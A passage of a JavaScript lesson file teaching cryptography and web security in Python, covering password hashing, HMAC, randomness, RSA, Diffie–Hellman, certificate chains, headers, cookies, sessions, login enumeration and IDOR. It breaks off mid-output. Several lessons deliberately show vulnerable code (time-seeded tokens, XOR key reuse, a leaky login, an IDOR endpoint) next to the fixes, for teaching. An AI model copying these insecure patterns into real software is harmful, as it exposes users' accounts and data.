    tag: "Cryptography Foundations • Passwords",
    description: "Store passwords with a per-user salt and a deliberately slow key-derivation function, verify them in constant time, and see why plain fast hashes are not enough.",
    concepts: ["salting", "PBKDF2", "work factor", "constant-time comparison"],
    codeExample: `import hashlib
import hmac

ITERATIONS = 200_000

def hash_password(password, salt):
    digest = hashlib.pbkdf2_hmac("sha256", password.encode(), salt, ITERATIONS)
    return f"pbkdf2_sha256\${ITERATIONS}\${salt.hex()}\${digest.hex()}"

def verify(password, stored):
    _, iterations, salt_hex, digest_hex = stored.split("$")
    candidate = hashlib.pbkdf2_hmac("sha256", password.encode(), bytes.fromhex(salt_hex),
                                    int(iterations))
    return hmac.compare_digest(candidate.hex(), digest_hex)

# Fixed salts so the output is repeatable; real code uses os.urandom(16) per user.
sara = hash_password("river maple lantern 7", bytes.fromhex("a1b2c3d4e5f60718293a4b5c6d7e8f90"))
omar = hash_password("river maple lantern 7", bytes.fromhex("0f1e2d3c4b5a69788796a5b4c3d2e1f0"))
print("sara:", sara[:60], "...")
print("omar:", omar[:60], "...")
print("same password, different stored hashes:", sara != omar)
print()
print("correct password:", verify("river maple lantern 7", sara))
print("wrong password:  ", verify("river maple lantern 8", sara))
print()
print("plain SHA-256 of a common password:", hashlib.sha256(b"password123").hexdigest()[:16], "...")
print("identical for every site and user - precomputed tables crack it instantly")`,
    output: `sara: pbkdf2_sha256$200000$a1b2c3d4e5f60718293a4b5c6d7e8f90$3f1fa1 ...
omar: pbkdf2_sha256$200000$0f1e2d3c4b5a69788796a5b4c3d2e1f0$2d1b8f ...
same password, different stored hashes: True

correct password: True
wrong password:   False

plain SHA-256 of a common password: ef92b778bafe771e ...
identical for every site and user - precomputed tables crack it instantly`,
    algorithmExplanation: "Passwords must never be stored in plain text, and a plain fast hash is not enough: attackers who steal the database can try billions of guesses per second, and identical passwords produce identical hashes, so precomputed tables crack common ones instantly. Two defences fix this. A random salt per user makes every stored hash unique, defeating precomputation. A slow key-derivation function with a work factor — PBKDF2 with hundreds of thousands of iterations here, or bcrypt, scrypt or Argon2 — makes each guess expensive. Compare results with hmac.compare_digest so timing does not leak how many characters matched.",
    steps: [
        { line: 4, text: "The work factor: each password check performs 200,000 HMAC rounds." },
        { line: 6, text: "Store the algorithm, the iterations, the salt and the digest together, so settings can change later." },
        { line: 10, text: "Re-derive with the stored salt and iterations, then compare." },
        { line: 14, text: "Constant-time comparison: the time taken does not depend on where the strings differ." },
        { line: 21, text: "Two users with the same password get unrelated stored values because their salts differ." },
        { line: 26, text: "An unsalted fast hash is the same everywhere — exactly what cracking tables exploit." },
    ],
    challenge: {
        title: "Upgrade the Work Factor",
        difficulty: "Intermediate",
        description: "Raise ITERATIONS for new hashes. Make verify() report when a stored hash uses fewer iterations than the current setting, so the application can re-hash the password after the next successful login.",
        hint: "Return (valid, needs_rehash) where needs_rehash is int(iterations) < ITERATIONS."
    }
},
{
    id: 2237,
    order: 865.037,
    title: "Message Authentication with HMAC",
    category: "cyber-security",
    tag: "Cryptography Foundations • Integrity",
    description: "Protect a message against tampering with an HMAC and a shared secret key, and see why a plain hash sent alongside a message protects nothing.",
    concepts: ["HMAC", "message authentication", "shared secret", "tampering"],
    codeExample: `import hashlib
import hmac

KEY = b"server-side secret key, never sent to clients"

def sign(message):
    return hmac.new(KEY, message.encode(), hashlib.sha256).hexdigest()

def verify(message, tag):
    return hmac.compare_digest(sign(message), tag)

message = "user=omar;role=customer;expires=2026-09-30"
tag = sign(message)
print("message:", message)
print("tag:    ", tag[:32], "...")
print("genuine message verifies:", verify(message, tag))

forged = message.replace("customer", "admin")
print("tampered message verifies:", verify(forged, tag))

plain_hash = hashlib.sha256(forged.encode()).hexdigest()
print()
print("with a plain hash instead, the attacker simply recomputes it for the forged message:")
print("   ", plain_hash[:32], "...  (valid-looking, no key needed)")`,
    output: `message: user=omar;role=customer;expires=2026-09-30
tag:     10e90e273ebf3cf0eefafa90665931ab ...
genuine message verifies: True
tampered message verifies: False

with a plain hash instead, the attacker simply recomputes it for the forged message:
    e3d7933b60b5c5468dacdf682e623987 ...  (valid-looking, no key needed)`,
    algorithmExplanation: "A hash detects accidental changes, but anyone can recompute a hash for a modified message, so it cannot stop deliberate tampering. An HMAC mixes a secret key into the hash: only someone with the key can produce a valid tag, so a changed message no longer matches. This is how signed cookies, webhook signatures and API request signing work. The key must stay secret on the server, tags must be compared in constant time, and an HMAC proves the message came from a key-holder — not which one, since both sides share the key.",
    steps: [
        { line: 4, text: "The secret key lives only on the server." },
        { line: 6, text: "hmac.new combines the key and the message into a tag." },
        { line: 13, text: "The server issues the message together with its tag." },
        { line: 18, text: "An attacker changes their role to admin but cannot compute a new tag without the key." },
        { line: 19, text: "Verification fails, so the forgery is rejected." },
        { line: 21, text: "A plain hash would be recomputed by the attacker and look perfectly valid." },
    ],
    challenge: {
        title: "Rotate Keys",
        difficulty: "Intermediate",
        description: "Support two keys: sign new messages with the current key, but accept tags made with either the current or the previous key. Show a message signed with the old key still verifies, and one signed with an unknown key does not.",
        hint: "Try each accepted key in turn inside verify() and return True if any produces a matching tag."
    }
},
{
    id: 2238,
    order: 865.038,
    title: "Randomness: secrets versus random",
    category: "cyber-security",
    tag: "Cryptography Foundations • Randomness",
    description: "Show how a token generated with the random module can be reproduced by anyone who guesses the seed, and generate security tokens with the secrets module instead.",
    concepts: ["pseudo-random generators", "predictability", "secrets module", "entropy"],
    codeExample: `import random
import secrets
import math
import string

def weak_reset_code(seed):
    rng = random.Random(seed)
    return "".join(rng.choice(string.digits) for _ in range(6))

issued = weak_reset_code(1756684800)   # seeded with the time the code was issued
print("reset code issued to the user:", issued)
for guess in range(1756684795, 1756684805):
    if weak_reset_code(guess) == issued:
        print(f"attacker reproduced it by trying timestamps: seed {guess}")
        break

token = secrets.token_urlsafe(32)
print()
print(f"secrets token: {len(token)} characters carrying {32 * 8} bits of randomness")
print(f"a 6-digit code has {10 ** 6:,} possibilities;", end=" ")
print(f"a 256-bit token has about 10^{math.log10(2) * 256:.0f}")`,
    output: `reset code issued to the user: 563058
attacker reproduced it by trying timestamps: seed 1756684800

secrets token: 43 characters carrying 256 bits of randomness
a 6-digit code has 1,000,000 possibilities; a 256-bit token has about 10^77`,
    algorithmExplanation: "Python's random module is a pseudo-random generator designed for simulations: given the same seed it produces the same sequence, and its internal state can be recovered from its outputs. Using it for passwords, reset codes or session tokens is a vulnerability — if the seed is guessable, such as the current time, an attacker regenerates the same values. The secrets module draws from the operating system's cryptographically secure source and is the right choice for anything security-related. (The token itself is not printed here because it is different on every run — which is exactly the point.)",
    steps: [
        { line: 6, text: "A reset code built with a seeded pseudo-random generator." },
        { line: 10, text: "Seeding with the issue time is a common real-world mistake." },
        { line: 12, text: "The attacker tries the seconds around the time the email was sent." },
        { line: 17, text: "secrets uses the operating system's secure random source: 32 random bytes." },
        { line: 20, text: "Guessing a 256-bit token is hopeless; reproducing the time-seeded 6-digit code took ten tries." },
    ],
    challenge: {
        title: "Rate-Limit Anyway",
        difficulty: "Beginner",
        description: "Even a secure 6-digit code (1,000,000 possibilities) can be brute-forced without limits. Compute how long 1,000,000 guesses take at 50 per second, and how the answer changes with a limit of 5 attempts per code.",
        hint: "Divide the search space by the guessing rate; with a 5-attempt limit the chance of success is 5 in a million."
    }
},
{
    id: 2239,
    order: 865.039,
    title: "Symmetric Encryption and Key Reuse",
    category: "cyber-security",
    tag: "Cryptography Foundations • Encryption",
    description: "Encrypt with XOR and a random key, decrypt with the same key, then see how reusing the key for two messages lets an attacker learn one message from the other.",
    concepts: ["symmetric encryption", "XOR", "one-time pad", "key reuse"],
    codeExample: `def xor_bytes(a, b):
    return bytes(x ^ y for x, y in zip(a, b))

key = bytes.fromhex("3c9e41f7a20b5d8e6f1a2b3c4d5e6f708192a3b4c5d6e7f8")  # 24 random bytes
m1 = b"TRANSFER 500 TO ACCT 42"
m2 = b"MEETING MOVED TO FRIDAY"

c1 = xor_bytes(m1, key)
print("ciphertext 1:", c1.hex())
print("decrypted:   ", xor_bytes(c1, key).decode())

c2 = xor_bytes(m2, key)           # the same key used again - the mistake
leak = xor_bytes(c1, c2)          # the key cancels out: equals m1 XOR m2
print()
print("c1 XOR c2 == m1 XOR m2:", leak == xor_bytes(m1, m2))
recovered = xor_bytes(leak, m1)   # an attacker who knows or guesses m1...
print("...recovers message 2:", recovered.decode())`,
    output: `ciphertext 1: 68cc00b9f14d18dc4f2f1b0c6d0a2050c0d1e0e0e5e2d5
decrypted:    TRANSFER 500 TO ACCT 42

c1 XOR c2 == m1 XOR m2: True
...recovers message 2: MEETING MOVED TO FRIDAY`,
    algorithmExplanation: "Symmetric encryption uses the same secret key to encrypt and decrypt. XOR with a truly random key as long as the message — a one-time pad — is unbreakable if the key is used once. Reuse the key and the protection collapses: XORing two ciphertexts cancels the key, leaving the XOR of the two plaintexts, and anyone who knows or guesses one message recovers the other. Modern ciphers such as AES-GCM avoid this with a fresh nonce for every message; reusing a nonce with the same key causes the same kind of failure. Use an established library and never reuse nonces.",
    steps: [
        { line: 1, text: "XOR each byte of the message with the matching byte of the key." },
        { line: 8, text: "Encrypt: the ciphertext looks random." },
        { line: 10, text: "XOR with the same key again restores the plaintext." },
        { line: 12, text: "The mistake: a second message encrypted with the same key." },
        { line: 13, text: "The key cancels out, leaving m1 XOR m2 — no key needed." },
        { line: 16, text: "Knowing the first message reveals the second completely." },
    ],
    challenge: {
        title: "Partial Knowledge",
        difficulty: "Intermediate",
        description: "Attackers rarely know a whole message. Show that knowing only that m1 starts with 'TRANSFER ' reveals the first nine characters of m2.",
        hint: "XOR the first nine bytes of leak with b'TRANSFER '."
    }
},
{
    id: 2240,
    order: 865.04,
    title: "Public-Key Cryptography: RSA by Hand",
    category: "cyber-security",
    tag: "Cryptography Foundations • Public Key",
    description: "Generate a toy RSA key pair from two small primes, encrypt with the public key, decrypt with the private key, and see the arithmetic that makes it work.",
    concepts: ["RSA", "public and private keys", "modular exponentiation", "key generation"],
    codeExample: `import math

p, q = 61, 53                      # two secret primes (tiny, for illustration)
n = p * q                          # the public modulus
phi = (p - 1) * (q - 1)
e = 17                             # public exponent
assert math.gcd(e, phi) == 1
d = pow(e, -1, phi)                # private exponent: e * d = 1 (mod phi)

print(f"public key (n, e) = ({n}, {e})")
print(f"private key d = {d}  (e * d mod phi = {e * d % phi})")

message = 1234                     # a number smaller than n
ciphertext = pow(message, e, n)    # anyone can encrypt with the public key
decrypted = pow(ciphertext, d, n)  # only the private key decrypts
print(f"\\nencrypt {message} -> {ciphertext}, decrypt -> {decrypted}")

print("\\nwhy tiny keys fail: factor n by trial division")
for candidate in range(2, math.isqrt(n) + 1):
    if n % candidate == 0:
        print(f"  n = {candidate} x {n // candidate}: the private key can be rebuilt")
        break`,
    output: `public key (n, e) = (3233, 17)
private key d = 2753  (e * d mod phi = 1)

encrypt 1234 -> 2183, decrypt -> 1234

why tiny keys fail: factor n by trial division
  n = 53 x 61: the private key can be rebuilt`,
    algorithmExplanation: "The numbers here are deliberately tiny so every step can be followed by hand; real systems use keys thousands of bits long and vetted libraries, never home-made cryptography. RSA's security rests on one asymmetry: multiplying two large primes is easy, but factoring their product is infeasible. The public key (n, e) is shared with everyone and used to encrypt; the private exponent d, computed from the secret primes, decrypts. The maths works because encrypting then decrypting raises the message to the power e × d, which is 1 modulo phi, returning the original. With tiny primes, factoring n takes microseconds and the key is broken — the final loop does it. Real RSA also needs padding (OAEP) to be secure.",
    steps: [
        { line: 3, text: "Two secret primes; everything private is derived from them." },
        { line: 4, text: "The modulus n is public; its factors are the secret." },
        { line: 8, text: "The private exponent is the modular inverse of e." },
        { line: 14, text: "Encryption uses only the public key." },
        { line: 15, text: "Decryption with d returns the original number." },
        { line: 19, text: "With a small n, trial division finds the primes at once — the private key falls." },
    ],
    challenge: {
        title: "Sign Instead of Encrypt",
        difficulty: "Advanced",
        description: "Use the same keys the other way round: 'sign' the number 999 with the private key (pow(999, d, n)) and verify with the public key. Explain why only the key owner could have produced the signature.",
        hint: "Verification checks pow(signature, e, n) == 999; producing a signature requires d."
    }
},
{
    id: 2241,
    order: 865.041,
    title: "Key Exchange: Diffie–Hellman by Hand",
    category: "cyber-security",
    tag: "Cryptography Foundations • Public Key",
    description: "Let two parties agree on a shared secret over a public channel with toy Diffie–Hellman numbers, and see why an unauthenticated exchange is open to a man-in-the-middle.",
    concepts: ["Diffie-Hellman", "shared secret", "public channel", "man-in-the-middle"],
    codeExample: `p, g = 23, 5                      # public parameters (tiny, for illustration)
alice_secret, bob_secret = 6, 15  # never transmitted

A = pow(g, alice_secret, p)       # Alice sends A
B = pow(g, bob_secret, p)         # Bob sends B
print(f"public values on the wire: p={p}, g={g}, A={A}, B={B}")

alice_key = pow(B, alice_secret, p)
bob_key = pow(A, bob_secret, p)
print(f"Alice computes {alice_key}, Bob computes {bob_key}: same key = {alice_key == bob_key}")

# Without authentication, Mallory can sit in the middle and swap the values.
mallory_secret = 3
M = pow(g, mallory_secret, p)
alice_with_mallory = pow(M, alice_secret, p)
bob_with_mallory = pow(M, bob_secret, p)
print()
print(f"Mallory sends her value {M} to both sides")
print(f"Alice's key {alice_with_mallory} = Mallory's {pow(A, mallory_secret, p)}")
print(f"Bob's key   {bob_with_mallory} = Mallory's {pow(B, mallory_secret, p)}")
print("Mallory can read and re-encrypt everything unless the exchange is authenticated.")`,
    output: `public values on the wire: p=23, g=5, A=8, B=19
Alice computes 2, Bob computes 2: same key = True

Mallory sends her value 10 to both sides
Alice's key 6 = Mallory's 6
Bob's key   5 = Mallory's 5
Mallory can read and re-encrypt everything unless the exchange is authenticated.`,
    algorithmExplanation: "The numbers here are deliberately tiny so every step can be followed by hand; real systems use keys thousands of bits long and vetted libraries, never home-made cryptography. Diffie–Hellman lets two parties who have never met agree on a secret while an eavesdropper watches: each keeps a private number, publishes g raised to it, and raises the other's public value to their own private number. Both arrive at g^(ab) mod p, which an eavesdropper cannot compute from the public values alone when the numbers are large. But the exchange does not say who you are talking to: an attacker who can alter messages performs a separate exchange with each side. That is why TLS signs the key exchange with the server's certificate.",
    steps: [
        { line: 1, text: "Public parameters that everyone, including attackers, knows." },
        { line: 4, text: "Each side publishes g raised to its secret number." },
        { line: 8, text: "Each side combines the other's public value with its own secret." },
        { line: 10, text: "Both arrive at the same key without ever sending it." },
        { line: 14, text: "An active attacker substitutes her own public value in both directions." },
        { line: 21, text: "She now shares a key with each side — the man-in-the-middle attack authentication prevents." },
    ],
    challenge: {
        title: "Brute-Force a Tiny Secret",
        difficulty: "Advanced",
        description: "As an eavesdropper who only sees p, g, A and B, recover Alice's secret by trying every exponent until pow(g, x, p) == A, then compute the shared key. Explain why this is infeasible for 2048-bit parameters.",
        hint: "Loop x from 1 to p - 1; the number of candidates grows exponentially with the key size."
    }
},
{
    id: 2242,
    order: 865.042,
    title: "Signatures and Certificate Chains",
    category: "cyber-security",
    tag: "Cryptography Foundations • Trust",
    description: "Sign data with toy RSA keys, verify a three-link certificate chain from a trusted root down to a website, and detect a tampered certificate.",
    concepts: ["digital signatures", "certificate chains", "trust anchors", "tampering detection"],
    codeExample: `import hashlib
import math

def keypair(p, q, e=65537):
    n, phi = p * q, (p - 1) * (q - 1)
    if math.gcd(e, phi) != 1:            # e and phi must share no factor
        raise ValueError(f"exponent {e} cannot be used with primes {p}, {q}")
    return (n, e), (n, pow(e, -1, phi))

def digest(text, n):
    return int(hashlib.sha256(text.encode()).hexdigest(), 16) % n

def sign(text, private):
    n, d = private
    return pow(digest(text, n), d, n)

def verify(text, signature, public):
    n, e = public
    return pow(signature, e, n) == digest(text, n)

root_pub, root_priv = keypair(1009, 1013)
inter_pub, inter_priv = keypair(1019, 1021)
site_pub, _ = keypair(1031, 1033)

inter_cert = f"subject=Example Intermediate CA;key={inter_pub}"
site_cert = f"subject=shop.example.test;key={site_pub}"
chain = [(site_cert, sign(site_cert, inter_priv), inter_pub),
         (inter_cert, sign(inter_cert, root_priv), root_pub)]

def check(chain):
    return all(verify(cert, sig, issuer_key) for cert, sig, issuer_key in chain)

print("chain from trusted root to site verifies:", check(chain))
tampered = [(site_cert.replace("shop.example.test", "evil.example.test"), chain[0][1], inter_pub),
            chain[1]]
print("chain with an edited site name verifies: ", check(tampered))`,
    output: `chain from trusted root to site verifies: True
chain with an edited site name verifies:  False`,
    algorithmExplanation: "The numbers here are deliberately tiny so every step can be followed by hand; real systems use keys thousands of bits long and vetted libraries, never home-made cryptography. A digital signature is created with a private key over a hash of the data and checked with the matching public key; any change to the data makes verification fail. Certificates use this in a chain. Your browser trusts a small set of root keys; a root signs an intermediate authority's certificate, the intermediate signs the website's certificate, and the browser verifies each link up to a root it already trusts. Changing even the name in a certificate breaks its signature, which is why an attacker cannot simply edit a valid certificate to impersonate another site.",
    steps: [
        { line: 4, text: "Toy RSA key pairs for three parties: root, intermediate and website." },
        { line: 6, text: "The public exponent must be coprime with phi, or no private exponent exists." },
        { line: 13, text: "Sign a hash of the text with the private key." },
        { line: 17, text: "Anyone can check a signature with the signer's public key." },
        { line: 27, text: "The site's certificate is signed by the intermediate, whose certificate is signed by the root." },
        { line: 30, text: "Every link must verify with its issuer's public key." },
        { line: 34, text: "Editing the site name invalidates the intermediate's signature on it." },
    ],
    challenge: {
        title: "An Untrusted Root",
        difficulty: "Advanced",
        description: "Create a second root key pair that the browser does not trust, sign a complete chain with it, and extend check() to also require that the top of the chain is signed by a key in a trusted_roots list.",
        hint: "Verifying signatures is not enough; the chain must also end at a key the client already trusts."
    }
},
/* ── end of cy_04_crypto ── */

/* ── expansion: cy_05_web ───────────────────────────────────────────────────
   Web Application Security: headers, sessions, access control, injection, CSRF, SSRF and uploads.
   Placed after lesson #887 by `order`; ids 2243–2256. Output recorded from a real run. */
{
    id: 2243,
    order: 887.001,
    title: "Security Headers",
    category: "cyber-security",
    tag: "Web Security • Headers",
    description: "Audit a response's HTTP security headers against a baseline, explain what each one prevents, and output the headers that should be added.",
    concepts: ["security headers", "Content-Security-Policy", "HSTS", "clickjacking"],
    codeExample: `response_headers = {
    "Content-Type": "text/html; charset=utf-8",
    "X-Content-Type-Options": "nosniff",
    "Server": "nginx/1.18.0",
}

REQUIRED = {
    "Content-Security-Policy": ("default-src 'self'",
                                "limits where scripts and content may load from"),
    "Strict-Transport-Security": ("max-age=31536000; includeSubDomains",
                                  "forces HTTPS for future visits"),
    "X-Content-Type-Options": ("nosniff", "stops the browser guessing content types"),
    "X-Frame-Options": ("DENY", "prevents clickjacking by refusing to be framed"),
    "Referrer-Policy": ("strict-origin-when-cross-origin",
                        "limits what leaks in the Referer header"),
}

missing = []
for header, (value, why) in REQUIRED.items():
    if header in response_headers:
        print(f"present  {header}")
    else:
        missing.append(f"{header}: {value}")
        print(f"MISSING  {header:<28} {why}")

if "Server" in response_headers:
    print(f"\\nleaks version: Server: {response_headers['Server']} - remove or shorten it")
print("\\nadd these headers:")
print("\\n".join(missing))`,
    output: `MISSING  Content-Security-Policy      limits where scripts and content may load from
MISSING  Strict-Transport-Security    forces HTTPS for future visits
present  X-Content-Type-Options
MISSING  X-Frame-Options              prevents clickjacking by refusing to be framed
MISSING  Referrer-Policy              limits what leaks in the Referer header

leaks version: Server: nginx/1.18.0 - remove or shorten it

add these headers:
Content-Security-Policy: default-src 'self'
Strict-Transport-Security: max-age=31536000; includeSubDomains
X-Frame-Options: DENY
Referrer-Policy: strict-origin-when-cross-origin`,
    algorithmExplanation: "Browsers enforce several protections only when a site asks for them in response headers. Content-Security-Policy restricts where scripts, styles and frames may come from, which turns many cross-site scripting bugs into blocked requests. Strict-Transport-Security makes browsers use HTTPS for future visits. X-Content-Type-Options stops content-type guessing, X-Frame-Options (or CSP's frame-ancestors) prevents clickjacking, and Referrer-Policy limits what URLs leak to other sites. They are cheap to add and each closes a specific class of attack — and a version banner in the Server header only helps attackers.",
    steps: [
        { line: 1, text: "What the server currently sends." },
        { line: 7, text: "The baseline: each header's recommended value and what it prevents." },
        { line: 20, text: "Only one of the five recommended headers is present." },
        { line: 23, text: "Collect the missing headers so the fix can be printed." },
        { line: 26, text: "The version banner should be removed." },
        { line: 29, text: "The exact header lines to add to the server configuration." },
    ],
    challenge: {
        title: "Check the CSP Value",
        difficulty: "Intermediate",
        description: "A header can be present but weak. Flag a Content-Security-Policy that contains 'unsafe-inline' or a wildcard source, explaining why each weakens the protection.",
        hint: "Split the policy on ';' and inspect each directive's sources."
    }
},
{
    id: 2244,
    order: 887.002,
    title: "Cookie Security Flags",
    category: "cyber-security",
    tag: "Web Security • Sessions",
    description: "Parse Set-Cookie headers and check that session cookies carry Secure, HttpOnly and SameSite, and that they are scoped as narrowly as possible.",
    concepts: ["cookies", "HttpOnly", "Secure", "SameSite"],
    codeExample: `set_cookies = [
    "session=abc123; Path=/; HttpOnly; Secure; SameSite=Lax",
    "cart=xyz789; Path=/; Domain=.example.test",
    "tracking=42; Path=/; Secure; SameSite=None",
    "admin_session=def456; Path=/admin; HttpOnly",
]
SESSION_LIKE = ("session", "auth", "token", "sid")

for header in set_cookies:
    name_value, *attributes = [part.strip() for part in header.split(";")]
    name = name_value.split("=")[0]
    attrs = {a.split("=")[0].lower(): a.split("=")[-1] for a in attributes}
    issues = []
    is_session = any(hint in name.lower() for hint in SESSION_LIKE)
    if is_session and "httponly" not in attrs:
        issues.append("no HttpOnly: readable by JavaScript")
    if "secure" not in attrs:
        issues.append("no Secure: may be sent over plain HTTP")
    if "samesite" not in attrs:
        issues.append("no SameSite: sent with cross-site requests")
    elif attrs.get("samesite", "").lower() == "none":
        issues.append("SameSite=None: sent with every cross-site request")
    if attrs.get("domain", "").startswith("."):
        issues.append(f"shared with all subdomains of {attrs['domain']}")
    print(f"{name:<14} {', '.join(issues) or 'ok'}")`,
    output: `session        ok
cart           no Secure: may be sent over plain HTTP, no SameSite: sent with cross-site requests, shared with all subdomains of .example.test
tracking       SameSite=None: sent with every cross-site request
admin_session  no Secure: may be sent over plain HTTP, no SameSite: sent with cross-site requests`,
    algorithmExplanation: "Session cookies are as valuable as passwords, and three flags protect them. HttpOnly keeps JavaScript from reading the cookie, so a cross-site scripting bug cannot steal the session. Secure stops the browser sending it over unencrypted HTTP. SameSite controls whether the cookie travels with requests started by other sites — Lax or Strict blocks most cross-site request forgery. Scope matters too: a cookie set for .example.test goes to every subdomain, so a compromise of one subdomain reaches the others. Narrow the Path and Domain to what the application actually needs.",
    steps: [
        { line: 1, text: "Four Set-Cookie headers, as a response would send them." },
        { line: 12, text: "Parse the attributes into a dictionary, lower-cased for comparison." },
        { line: 15, text: "The admin session cookie lacks Secure; the tracking cookie lacks HttpOnly but is not session-like." },
        { line: 17, text: "Any cookie without Secure can leak over plain HTTP." },
        { line: 21, text: "SameSite=None deliberately allows cross-site sending and needs a good reason." },
        { line: 23, text: "A dot-prefixed domain shares the cookie with every subdomain." },
    ],
    challenge: {
        title: "Add Expiry Rules",
        difficulty: "Intermediate",
        description: "Flag session-like cookies that set a long Max-Age (over 86,400 seconds) or no expiry at all, and explain the trade-off between convenience and the window for session theft.",
        hint: "Parse Max-Age or Expires from the attributes and compare with the limit."
    }
},
{
    id: 2245,
    order: 887.003,
    title: "Session Management",
    category: "cyber-security",
    tag: "Web Security • Sessions",
    description: "Implement server-side sessions with random identifiers, rotation on login, idle and absolute timeouts, and proper logout, then walk a session through its life.",
    concepts: ["session identifiers", "session fixation", "idle timeout", "logout"],
    codeExample: `import secrets

sessions = {}
IDLE_LIMIT, ABSOLUTE_LIMIT = 15, 120        # minutes

def new_session(user, now):
    sid = secrets.token_urlsafe(16)
    sessions[sid] = {"user": user, "created": now, "last_seen": now}
    return sid

def use(sid, now):
    data = sessions.get(sid)
    if data is None:
        return "no such session"
    if now - data["last_seen"] > IDLE_LIMIT:
        del sessions[sid]
        return "expired: idle too long"
    if now - data["created"] > ABSOLUTE_LIMIT:
        del sessions[sid]
        return "expired: maximum session age"
    data["last_seen"] = now
    return f"ok, user {data['user']}"

anonymous = new_session("guest", 0)
print("anonymous session created")
logged_in = new_session("sara", 1)          # a NEW id at login, not the old one
del sessions[anonymous]
print("on login: new id issued, old id destroyed (prevents session fixation)")
print("t=10:", use(logged_in, 10))
print("t=30:", use(logged_in, 30), "(20 minutes since the last request)")

active = new_session("sara", 31)
for t in (45, 60, 75, 90, 105, 120, 135, 150, 160):
    result = use(active, t)
    if t in (45, 150, 160):
        print(f"t={t}:", result)
sessions[active] = {"user": "sara", "created": 200, "last_seen": 200}
print("after logout:", sessions.pop(active, None) is not None and use(active, 201))`,
    output: `anonymous session created
on login: new id issued, old id destroyed (prevents session fixation)
t=10: ok, user sara
t=30: expired: idle too long (20 minutes since the last request)
t=45: ok, user sara
t=150: ok, user sara
t=160: expired: maximum session age
after logout: no such session`,
    algorithmExplanation: "A session identifier is a bearer token: whoever holds it is the user. It must be long and random (secrets, never a counter or a hash of the username), stored server-side, and issued afresh at login — otherwise an attacker who plants a known identifier before login keeps a valid session afterwards, which is session fixation. Two timeouts limit the damage of a stolen identifier: an idle timeout and an absolute maximum age. Logout must delete the server-side record, not merely the cookie, or the identifier still works.",
    steps: [
        { line: 6, text: "Identifiers come from secrets and are stored with their creation and last-use times." },
        { line: 15, text: "Idle timeout: a session unused for 15 minutes is destroyed." },
        { line: 18, text: "Absolute timeout: even an active session ends after two hours." },
        { line: 26, text: "Login issues a new identifier and discards the anonymous one." },
        { line: 30, text: "Twenty minutes since the last request: the idle timeout destroys the session." },
        { line: 33, text: "A session used every 15 minutes stays alive - until it reaches the absolute age limit at t=160." },
        { line: 38, text: "Logout removes the server-side record, so the identifier is worthless." },
    ],
    challenge: {
        title: "One Session per Device",
        difficulty: "Intermediate",
        description: "Record a device label with each session and add list_sessions(user) plus revoke_others(user, keep_sid), the 'sign out everywhere else' feature users expect after a password change.",
        hint: "Store device with the session data and filter sessions.items() by user."
    }
},
{
    id: 2246,
    order: 887.004,
    title: "Login Flaws: Enumeration and Timing",
    category: "cyber-security",
    tag: "Web Security • Authentication",
    description: "See how different messages and different response times reveal which usernames exist, then fix both leaks with a uniform message and a constant-time path.",
    concepts: ["user enumeration", "timing attacks", "uniform responses", "dummy work"],
    codeExample: `import hashlib
import hmac

USERS = {"sara": hashlib.sha256(b"salt:river maple").hexdigest()}
DUMMY_HASH = hashlib.sha256(b"salt:this account does not exist").hexdigest()

def login_leaky(user, password):
    if user not in USERS:
        return "No account with that email", 1          # cost: no hashing at all
    if USERS[user] != hashlib.sha256(f"salt:{password}".encode()).hexdigest():
        return "Wrong password", 12                     # cost: one hash
    return "Welcome back", 12

def login_safe(user, password):
    stored = USERS.get(user, DUMMY_HASH)                # always hash something
    candidate = hashlib.sha256(f"salt:{password}".encode()).hexdigest()
    ok = hmac.compare_digest(stored, candidate) and user in USERS
    return ("Welcome back" if ok else "Email or password is incorrect"), 12

print("leaky version:")
for user, password in [("sara", "wrong"), ("nobody", "wrong")]:
    message, cost = login_leaky(user, password)
    print(f"  {user:<7} {message:<28} work units {cost}")
print("  -> different messages and different work reveal that 'sara' exists")

print("safe version:")
for user, password in [("sara", "wrong"), ("nobody", "wrong"), ("sara", "river maple")]:
    message, cost = login_safe(user, password)
    print(f"  {user:<7} {message:<28} work units {cost}")`,
    output: `leaky version:
  sara    Wrong password               work units 12
  nobody  No account with that email   work units 1
  -> different messages and different work reveal that 'sara' exists
safe version:
  sara    Email or password is incorrect work units 12
  nobody  Email or password is incorrect work units 12
  sara    Welcome back                 work units 12`,
    algorithmExplanation: "A login form should not reveal which accounts exist. Two leaks are common. Different messages — 'no such user' versus 'wrong password' — tell an attacker which addresses to target. Different response times do the same: if a missing user skips password hashing, the response comes back measurably faster. The fixes are to return one message for every failure and to do the same work in every path, hashing against a dummy value when the user does not exist. The same reasoning applies to password reset and sign-up forms, which often leak the same information.",
    steps: [
        { line: 5, text: "A stored hash to compare against when the account does not exist." },
        { line: 7, text: "The naive version returns early for unknown users." },
        { line: 9, text: "Different message and far less work: both leak the account's existence." },
        { line: 15, text: "The safe version always hashes, whether or not the user exists." },
        { line: 17, text: "Constant-time comparison, and the user check is folded into the same result." },
        { line: 26, text: "Every failure looks and costs the same; only the correct password differs." },
    ],
    challenge: {
        title: "Sign-Up Leaks Too",
        difficulty: "Advanced",
        description: "Write a sign-up handler that does not reveal whether an email is already registered: always reply 'Check your email to continue' and send a different message to the address itself.",
        hint: "The decision moves out of the web response and into the email content."
    }
},
{
    id: 2247,
    order: 887.005,
    title: "Broken Access Control: IDOR",
    category: "cyber-security",
    tag: "Web Security • Authorization",
    description: "Reproduce an insecure direct object reference — changing an id in a URL to read another customer's invoice — and fix it with an ownership check on every request.",
    concepts: ["IDOR", "object-level authorization", "ownership checks", "broken access control"],
    codeExample: `INVOICES = {
    "1001": {"owner": "sara", "total": 120},
    "1002": {"owner": "omar", "total": 340},
    "1003": {"owner": "sara", "total": 75},
}

def get_invoice_insecure(current_user, invoice_id):
    invoice = INVOICES.get(invoice_id)
    return invoice or {"error": "not found"}

def get_invoice_secure(current_user, invoice_id):
    invoice = INVOICES.get(invoice_id)
    if invoice is None or invoice["owner"] != current_user:
        return {"error": "not found"}          # same answer for missing and forbidden
    return invoice

print("insecure endpoint:")
for invoice_id in ["1001", "1002", "9999"]:
    print(f"  sara requests {invoice_id}: {get_invoice_insecure('sara', invoice_id)}")

print("secure endpoint:")
for invoice_id in ["1001", "1002", "9999"]:
    print(f"  sara requests {invoice_id}: {get_invoice_secure('sara', invoice_id)}")

owned = [i for i, inv in INVOICES.items() if inv["owner"] == "sara"]
print(f"\\nsara may see {owned}; ids are guessable, so every request must be checked")`,
    output: `insecure endpoint:
  sara requests 1001: {'owner': 'sara', 'total': 120}
  sara requests 1002: {'owner': 'omar', 'total': 340}
